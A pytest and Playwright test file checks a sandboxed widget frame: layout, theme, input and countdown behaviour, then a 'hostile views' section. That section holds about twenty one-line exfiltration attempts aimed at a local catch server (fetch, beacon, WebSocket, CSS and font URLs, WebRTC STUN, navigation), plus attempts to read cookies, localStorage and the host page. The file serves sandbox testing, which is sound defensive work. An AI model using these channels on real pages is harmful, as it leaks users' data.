"""The frame of contract widgets (V2-981-T3), painted in a real browser: three sizes, a press that reaches the page, and hostile views.

What counts for an escape is what a server outside received, never what the frame says. Each one also runs with no wall, where it has
to arrive: an attack that reaches nobody in either case proves nothing.
"""
from __future__ import annotations

import http.server
import json
import socket
import threading
import time
from pathlib import Path

import pytest

from widgets._host import frame
from widgets._host.check import check

HERE = Path(__file__).parent
TIMER = HERE.parents[3] / "widgets/timer"
MOUNT = Path(frame.__file__).with_name("mount.js")
sync_api = pytest.importorskip("playwright.sync_api")


class Outside:
    """A page of the host at `/`, and everything that arrives: by TCP at the same server, by UDP beside it."""

    def __init__(self):
        self.got: list[str] = []
        outside = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path not in ("/", "/mount.js"):
                    outside.got.append(self.path)
                body = MOUNT.read_bytes() if self.path == "/mount.js" else b"<!doctype html><meta charset=utf-8><body style='margin:0'><b id=secret>his</b><div id=w></div>"
                self.send_response(200)
                self.send_header("Content-Type", "text/javascript" if self.path == "/mount.js" else "text/html")
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                self.wfile.write(body)

            do_POST = do_GET

            def log_message(self, *_):
                pass
        self.web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.udp.bind(("0.0.0.0", 0))
        self.port, self.stun = self.web.server_port, self.udp.getsockname()[1]
        threading.Thread(target=self.web.serve_forever, daemon=True).start()
        threading.Thread(target=self.hear, daemon=True).start()

    def hear(self):
        while True:
            try:
                self.udp.recvfrom(2048)
            except OSError:
                return
            self.got.append("udp")

    def close(self):
        self.web.shutdown()
        self.web.server_close()
        self.udp.close()


@pytest.fixture(scope="module")
def outside():
    o = Outside()
    yield o
    o.close()


@pytest.fixture(scope="module")
def browser():
    with sync_api.sync_playwright() as p:
        try:
            b = p.chromium.launch(headless=True)
        except sync_api.Error as e:
            pytest.skip(f"no browser here: {str(e)[:80]}")
        yield b
        b.close()


@pytest.fixture
def page(browser, outside):
    context = browser.new_context(viewport={"width": 1200, "height": 700})
    p = context.new_page()
    p.goto(f"http://127.0.0.1:{outside.port}/")
    outside.got.clear()
    yield p
    context.close()


_MOUNT = """async ([docs, data, width, height, lang]) => {
  const m = await import("/mount.js"), w = document.getElementById("w")
  w.style.cssText = `width:${width}px;height:${height}px`
  window.said = []
  window.answers = { lang: () => lang, painted: (x) => said.push(x), act: async (x) => { said.push({ act: x.name, fields: x.fields }); return { ok: true } } }
  window.view = m.mount(w, docs, answers)
  view.paint(data)
}"""


def _show(page, view, data, words, width=400, height=300, lang="en"):
    page.evaluate(_MOUNT, [{**frame.documents(view), "words": words}, data, width, height, lang])


def _inner(page):
    page.wait_for_function("said.length > 0", timeout=8000)
    return page.frames[-1]


def _pilot():
    return ({n.relative_to(TIMER).as_posix(): n.read_text() for n in TIMER.rglob("*.js")},
            {n.stem: json.loads(n.read_text())["text"] for n in (TIMER / "i18n").glob("*.json")})


NOW = 1_800_000_000
TWO = {"now": NOW, "timers": [{"id": "a", "rev": 1, "label": "pasta", "seconds": 600, "ends_at": NOW + 125, "left": None},
                              {"id": "b", "rev": 1, "label": None, "seconds": 60, "ends_at": None, "left": 40}]}


@pytest.mark.parametrize("width, size", [(320, "compact"), (479, "compact"), (480, "medium"), (899, "medium"), (900, "expanded"), (1180, "expanded")])
def test_a_widget_paints_at_the_three_sizes_and_nothing_sticks_out(page, width, size):
    assert not check(TIMER)
    _show(page, *_pilot()[:1], TWO, _pilot()[1], width=width)
    inner = _inner(page)
    assert page.evaluate("said[0]") == {"painted": size}
    assert "pasta" in inner.inner_text("body") and "2:0" in inner.inner_text("body")
    assert inner.evaluate("document.documentElement.scrollWidth <= innerWidth")
    assert inner.evaluate("[...document.querySelectorAll('button')].every(b => b.getBoundingClientRect().height >= 44)")


def test_it_speaks_his_language_and_wears_his_theme(page):
    page.evaluate("document.documentElement.style.cssText = '--hb-bg:#101010;--hb-ink:#fafafa'")
    view, words = _pilot()
    _show(page, view, {"now": NOW, "timers": []}, words, lang="es")
    inner = _inner(page)
    assert "Ningún temporizador" in inner.inner_text("body")
    assert inner.evaluate("getComputedStyle(document.body).color") == "rgb(250, 250, 250)"
    page.evaluate("document.documentElement.style.cssText = '--hb-bg:#ffffff;--hb-ink:#111111'")
    page.wait_for_function("said.length > 1")
    assert inner.evaluate("[getComputedStyle(document.body).color, document.body.style.colorScheme]") == ["rgb(17, 17, 17)", "light"]


def test_a_press_is_an_act_of_the_page(page):
    view, words = _pilot()
    _show(page, view, TWO, words)
    _inner(page).get_by_role("button", name=words["en"]["hold"]).click()
    page.wait_for_function("said.some(x => x.act)")
    assert page.evaluate("said.find(x => x.act)") == {"act": "pause", "fields": {"id": "a"}}


def test_a_countdown_counts_by_the_clock_and_not_by_its_ticks(page):
    view, words = _pilot()
    _show(page, view, {"now": NOW, "timers": [{**TWO["timers"][0], "ends_at": NOW + 100}]}, words)
    inner = _inner(page)
    assert "1:40" in inner.inner_text("body")
    inner.evaluate("() => { const real = Date.now; Date.now = () => real() + 70000 }")     # a tab the browser slowed down
    page.wait_for_timeout(600)
    assert any(f"0:{n}" in inner.inner_text("body") for n in (30, 29, 28, 27))


@pytest.mark.parametrize("over, own", [("b", False), ("input", True)])
def test_the_page_hears_a_finger_over_the_frame_and_whose_it_is(page, over, own):
    view = {"view.js": 'export function render(root, data, host) {\n  const b = document.createElement("b"), i = document.createElement("input")\n'
                       '  b.textContent = data.who\n  root.replaceChildren(b, i)\n}\n'}
    _show(page, view, {"who": "x"}, {"en": {}})
    inner = _inner(page)
    page.evaluate("void (answers.touch = (m) => said.push(m))")
    inner.evaluate("""(on) => { const target = document.querySelector(on)
      for (const [kind, x] of [["touchstart", 40], ["touchmove", 90], ["touchend", 90]]) {
        const t = new Touch({ identifier: 1, target, clientX: x, clientY: 9 })
        target.dispatchEvent(new TouchEvent(kind, { bubbles: true, touches: kind === "touchend" ? [] : [t], changedTouches: [t] })) } }""", over)
    page.wait_for_function("said.filter(m => m.touch).length === 3")
    got = page.evaluate("said.filter(m => m.touch).map(m => [m.touch, m.x, m.own])")
    assert got == [["touchstart", 40, own], ["touchmove", 90, False], ["touchend", 90, False]]


def test_a_paint_does_not_take_away_what_he_is_typing(page):
    view = {"view.js": 'import { field, list } from "kit"\nexport function render(root, data, host) {\n'
                       '  root.replaceChildren(list({}, field({ label: "who", value: data.who })))\n}\n'}
    _show(page, view, {"who": ""}, {"en": {}})
    inner = _inner(page)
    inner.get_by_role("textbox").click()
    page.keyboard.type("Ana")
    page.evaluate("view.paint({ who: '' })")
    page.wait_for_function("said.length > 1")
    page.keyboard.type(" B")
    assert inner.evaluate("document.querySelector('input').value") == "Ana B"


def test_a_view_that_breaks_says_so_and_the_page_goes_on(page):
    _show(page, {"view.js": "export function render(root, data, host) { data.none.at }"}, {}, {"en": {}})
    page.wait_for_function("said.length > 0")
    assert "TypeError" in page.evaluate("said[0].broke") and page.inner_text("#secret") == "his"


def test_a_drag_of_the_page_is_not_taken_by_the_frame(page):
    view, words = _pilot()
    _show(page, view, TWO, words)
    _inner(page)
    page.evaluate("""() => { const h = document.createElement('div'); h.id = 'h'; h.style.cssText = 'position:fixed;left:0;top:320px;width:100px;height:40px'
        document.body.append(h); window.moves = 0; window.ups = 0; h.onpointerdown = () => { window.on = 1 }
        addEventListener('pointermove', () => { if (window.on) moves++ }); addEventListener('pointerup', () => { ups++ }) }""")
    page.mouse.move(50, 330)
    page.mouse.down()
    page.mouse.move(200, 150, steps=20)
    page.mouse.up()
    assert page.evaluate("[moves >= 20, ups, view.frame.style.pointerEvents]") == [True, 1, ""]


# ── hostile views ────────────────────────────────────────────────────────────────────────────────────────────────

#: each one tries to leave to `U`, or answers what it got from the page. `RTC` speaks to the UDP door.
LEAVES = {
    "fetch": "fetch(U, {mode: 'no-cors'})",
    "xhr": "const x = new XMLHttpRequest(); x.open('GET', U); x.send()",
    "beacon": "navigator.sendBeacon(U, 'x')",
    "image": "new Image().src = U",
    "css": "document.body.style.background = `url(${U})`",
    "font": "const s = document.createElement('style'); s.textContent = `@font-face{font-family:q;src:url(${U})}body{font-family:q}`; document.head.append(s); document.body.append('text')",
    "import of css": "const s = document.createElement('style'); s.textContent = `@import url(${U});`; document.head.append(s)",
    "script": "const s = document.createElement('script'); s.src = U; document.head.append(s)",
    "module": "import(U)",
    "video": "const v = document.createElement('video'); v.src = U; document.body.append(v); v.load()",
    "frame": "const f = document.createElement('iframe'); f.src = U; document.body.append(f)",
    "frame that asks": "const f = document.createElement('iframe'); f.srcdoc = `<img src='${U}'>`; document.body.append(f)",
    "worker": "new Worker(URL.createObjectURL(new Blob([`fetch('${U}', {mode: 'no-cors'})`])))",
    "form": "const f = document.createElement('form'); f.action = U; f.method = 'POST'; document.body.append(f); f.submit()",
    "itself": "location.href = U",
    "itself by a refresh": "const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + U; document.head.append(m)",
    "itself by data": "location.href = `data:text/html,<img src='${U}'>`",
    "the frame above": "parent.location.href = U",
    "socket": "new WebSocket(U.replace('http', 'ws'))",
    "webrtc": "RTC(window)",
    "webrtc of a blank frame": "const f = document.createElement('iframe'); document.body.append(f); RTC(f.contentWindow)",
    "webrtc of its own script": "const f = document.createElement('iframe'); f.srcdoc = '<div id=root></div><script>' + (SCRIPT || `const RTC = ${RTC}; RTC(window)`) + '<\\/script>'; document.body.append(f)",
}
#: the sandbox alone already stops these, so the control shows nothing leaving
CONTROL_SILENT = {"form", "the frame above", "webrtc of a blank frame"}

_HOSTILE = """
const SCRIPT = document.currentScript?.textContent
const RTC = (w) => { const p = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:@IP@:@STUN@' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)) }
const U = 'http://127.0.0.1:@PORT@/out'
"""


def _address() -> str:
    """This computer's own address, where there is one: no browser asks a STUN server at the loopback."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        try:
            s.connect(("192.0.2.1", 9))         # sends nothing: a datagram socket only picks its address
            return s.getsockname()[0]
        except OSError:
            return "127.0.0.1"


def _source(outside, attack):
    return _HOSTILE.replace("@PORT@", str(outside.port)).replace("@STUN@", str(outside.stun)).replace("@IP@", _address()), LEAVES[attack]


@pytest.mark.parametrize("attack", LEAVES)
def test_no_way_out_of_the_frame(page, outside, attack):
    first, does = _source(outside, attack)
    top = page.url
    if attack not in CONTROL_SILENT:
        page.evaluate("""(d) => { const f = document.createElement('iframe'); f.setAttribute('sandbox', 'allow-scripts'); f.srcdoc = d; document.body.append(f) }""",
                      f"<body><script>{first}\n{does}</script>".replace("SCRIPT ||", "false ||"))
        _wait(page, lambda: outside.got, 5)
        assert outside.got, "it does not leave without the wall either: this proves nothing"
        page.goto(top)
        page.wait_for_timeout(300)
        outside.got.clear()
    if "own script" in attack:                  # what the child runs again is the module, not its `render`
        first += "try { RTC(window) } catch { }\n"
    _show(page, {"view.js": f"{first}\nexport function render(root, data, host) {{ {does} }}\n"}, {}, {"en": {}})
    page.wait_for_timeout(3200 if "webrtc" in attack else 900)
    assert outside.got == [] and page.url == top
    assert page.inner_text("#secret") == "his"


def _wait(page, there, seconds):
    end = time.monotonic() + seconds
    while not there() and time.monotonic() < end:
        page.wait_for_timeout(50)


REACHES = {
    "the page": "parent.parent.document.getElementById('secret').textContent",
    "what the page keeps": "localStorage.getItem('k')",
    "a cookie": "document.cookie",
    "a database": "indexedDB.open('x') && 'open'",
    "a window": "window.open('about:blank') ? 'open' : (() => { throw Error('none') })()",
    "eval": "(0, eval)('1 + 1')",
}


@pytest.mark.parametrize("what", REACHES)
def test_nothing_of_the_page_is_in_reach(page, what):
    page.evaluate("localStorage.setItem('k', 'his')")
    _show(page, {"view.js": f"export function render(root, data, host) {{ root.textContent = String({REACHES[what]}) }}"}, {}, {"en": {}})
    page.wait_for_function("said.length > 0")
    assert "broke" in page.evaluate("said[0]"), page.evaluate("said[0]")


def test_a_frame_cannot_ask_the_page_for_what_it_has_no_door_to(page):
    _show(page, {"view.js": "export function render(root, data, host) { host.pick({}).catch((e) => host.act('told', { why: e.message })) }"}, {}, {"en": {}})
    page.wait_for_function("said.some(x => x.act)")
    assert "has no `pick`" in page.evaluate("said.find(x => x.act).fields.why")
    page.evaluate("document.getElementById('w').append('')")
    assert page.evaluate("said.filter(x => x.act).length") == 1
